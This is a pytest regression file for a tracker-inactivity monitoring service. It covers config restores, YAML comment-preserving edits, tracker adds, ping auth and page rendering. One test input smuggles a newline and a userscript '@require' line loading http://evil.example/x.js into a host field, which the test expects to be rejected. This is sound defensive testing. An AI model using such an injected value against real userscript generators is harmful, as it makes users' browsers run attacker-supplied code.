#!/usr/bin/env python3
"""Regressions from the full review before v1.14.0 (2026-12-30).

Each of these was reproduced against the running service first. What they have
in common is being quiet: a restore that broke the page after reporting
nothing useful, a comment that vanished, a login filed under another tracker.

Run:  .venv/bin/python -m pytest tests/test_review_fixes.py -q
"""

import asyncio
import json
import os
import re
import socket
import tempfile
import threading
from html import unescape
from pathlib import Path

import pytest

_tmp = tempfile.mkdtemp(prefix="idlarr-review-test-")
os.environ["IDLARR_DB"] = str(Path(_tmp) / "test.db")
os.environ["IDLARR_CONFIG"] = str(Path(__file__).parent / "tests_fixture.yml")
os.environ.setdefault("IDLARR_TOKEN", "test-token")

import app  # noqa: E402

from fastapi.testclient import TestClient  # noqa: E402

BASE = """defaults:
  inactivity_days: 30
  timezone: UTC   # home
  check_hour: 9

trackers:
  - id: aaa
    name: "A"
    url: https://aaa.example/
    inactivity_days: 90   # seeding exempts
    notes: "x"

  # ---- section two ----
  - id: bbb
    name: "B"
    url: https://bbb.example/
"""


@pytest.fixture
def cfg(tmp_path, monkeypatch):
    path = tmp_path / "trackers.yml"
    path.write_text(BASE)
    monkeypatch.setattr(app, "CONFIG_PATH", path)
    monkeypatch.setattr(app, "TOKEN", "test-token")
    app._cfg_cache["data"] = None
    app.init_db()
    with app.db() as conn:
        conn.execute("DELETE FROM state")
        conn.execute("DELETE FROM events")
    yield path
    app._cfg_cache["data"] = None


@pytest.fixture
def client(cfg):
    return TestClient(app.app, raise_server_exceptions=False)


# ------------------------------------------------------------ restore

@pytest.mark.parametrize("old,new", [
    ("check_hour: 9", "check_hour: noon"),
    ("check_hour: 9", "check_hour: 30"),
    ("check_hour: 9", "alert_at_pct: high"),
    ('notes: "x"', "alert_at_pct: lots"),
    ('notes: "x"', 'host: "x.example/* evil"'),
])
def test_a_restore_that_could_not_load_is_refused_and_not_written(client, cfg, old, new):
    r = client.post("/api/config", json={"yaml": BASE.replace(old, new)})
    assert r.status_code == 400, r.text
    assert cfg.read_text() == BASE, "it was written before it was refused"
    assert client.get("/").status_code == 200


def test_a_restore_with_a_list_for_defaults_says_so(client, cfg):
    r = client.post("/api/config", json={"yaml": "defaults: [1]\ntrackers: []\n"})
    assert r.status_code == 400 and "defaults" in r.json()["detail"]


def test_a_good_restore_still_works(client, cfg):
    r = client.post("/api/config", json={"yaml": BASE.replace("check_hour: 9", "check_hour: 11")})
    assert r.status_code == 200 and app.load_config()["check_hour"] == 11


# ------------------------------------------------------------ line edits

def test_an_edit_keeps_the_comment_on_its_line(client, cfg):
    assert client.post("/api/limit/aaa", json={"inactivity_days": 60}).status_code == 200
    assert "inactivity_days: 60   # seeding exempts\n" in cfg.read_text()
    app.save_default_field("timezone", "Europe/Paris")
    assert 'timezone: "Europe/Paris"   # home\n' in cfg.read_text()


def test_a_hash_inside_quotes_is_not_a_comment(client, cfg):
    client.post("/api/limit/aaa", json={"notes": "rank # 1"})
    client.post("/api/limit/aaa", json={"notes": "plain"})
    assert 'notes: "plain"\n' in cfg.read_text()


@pytest.mark.parametrize("folded", ["notes: >-\n      one\n\n      # two",
                                    "notes: one\n      two"])
def test_a_multi_line_value_is_replaced_whole(client, cfg, folded):
    cfg.write_text(BASE.replace('notes: "x"', folded))
    app._cfg_cache["data"] = None
    r = client.post("/api/limit/aaa", json={"notes": "new"})
    assert r.status_code == 200, r.text
    assert cfg.read_text() == BASE.replace('notes: "x"', 'notes: "new"')


def test_removing_a_tracker_leaves_the_next_ones_heading(client, cfg):
    assert client.delete("/api/tracker/aaa").status_code == 200
    text = cfg.read_text()
    assert "# ---- section two ----\n  - id: bbb" in text and "seeding" not in text


@pytest.mark.parametrize("url", ["", "https://forum.aaa.example/"])
def test_editing_the_link_never_changes_what_the_script_covers(client, cfg, url):
    assert client.post("/api/limit/aaa", json={"url": url}).status_code == 200
    assert app.load_config()["trackers"][0]["host"] == "aaa.example"


# ------------------------------------------------------------ adding

@pytest.mark.parametrize("extra,code", [
    ({"host": "c.example/*\n// @require http://evil.example/x.js"}, 400),
    ({"auth_sel": "body"}, 400),
    ({"url": "https://www.aaa.example/x"}, 409),
    ({}, 200),
])
def test_add_checks_what_move_and_the_drawer_check(client, cfg, extra, code):
    r = client.post("/api/tracker", json={"name": "C", "url": "https://c.example/", **extra})
    assert r.status_code == code, r.text


# ------------------------------------------------------------ requests

def test_a_capital_letter_in_an_id_still_records(client, cfg):
    cfg.write_text(BASE.replace("id: aaa", "id: AAA"))
    app._cfg_cache["data"] = None
    r = client.post("/ping", json={"tracker": "AAA", "kind": "auth"},
                    headers={"Authorization": "Bearer test-token"})
    assert r.status_code == 200 and app.last_seen("AAA", "auth")


def test_a_token_with_an_accent_is_refused_not_a_crash(client, cfg):
    r = client.post("/ping", json={"tracker": "aaa"},
                    headers={"Authorization": b"Bearer \xe9"})
    assert r.status_code == 401


@pytest.mark.parametrize("answer", [b"\x15\x03\x01garbage\r\n", b""])
def test_an_import_from_something_that_is_not_http_explains_itself(client, cfg, answer):
    srv = socket.create_server(("127.0.0.1", 0))

    def serve():
        k, _ = srv.accept()
        k.recv(4096)
        k.sendall(answer)
        k.close()
    threading.Thread(target=serve, daemon=True).start()
    r = client.post("/api/import", json={
        "source": "prowlarr", "api_key": "k",
        "url": f"http://127.0.0.1:{srv.getsockname()[1]}"})
    srv.close()
    assert r.status_code == 502 and "http or https" in r.json()["detail"]


def test_the_activity_line_counts_trackers_not_lines(cfg, monkeypatch):
    monkeypatch.setattr(app, "notify_urls", lambda: ["json://x"])
    monkeypatch.setattr(app, "dispatch", lambda *a: (True, ""))
    monkeypatch.setattr(app, "status_url", lambda: "https://idlarr.test")
    asyncio.run(app.notify([{"id": "aaa", "name": "A", "reason": "r", "priority": "high"}]))
    assert app.read_activity("alert")["detail"] == "1 tracker(s)"


# ------------------------------------------------------------ the page

def test_a_note_with_an_entity_in_it_does_not_break_the_row(client, cfg):
    """The browser decodes the attribute, so `&quot;` in a note became a real
    quote inside the JSON and JSON.parse threw on every repaint of the page."""
    client.post("/api/limit/aaa", json={"notes": "say &quot;hi&quot; it's"})
    page = client.get("/").text
    raw = re.search(r"id=\"t-aaa\".*?data-row='([^']*)'", page, re.S).group(1)
    assert json.loads(unescape(raw))["notes"] == "say &quot;hi&quot; it's"


def test_no_data_is_drawn_the_same_by_server_and_script(client, cfg):
    cell = re.search(r'<td class="n">(.*?)<small>', client.get("/").text).group(1)
    assert cell == "\u2014" and "days_left===null)?'\\u2014'" in app.PAGE


def test_copy_never_selects_the_masked_field(cfg):
    assert "apik.select()" not in app.PAGE
    body = app.PAGE.split("const copyText=", 1)[1].split("const apicopy", 1)[0]
    assert "createElement('textarea')" in body and "if(document.execCommand('copy'))done()" in body
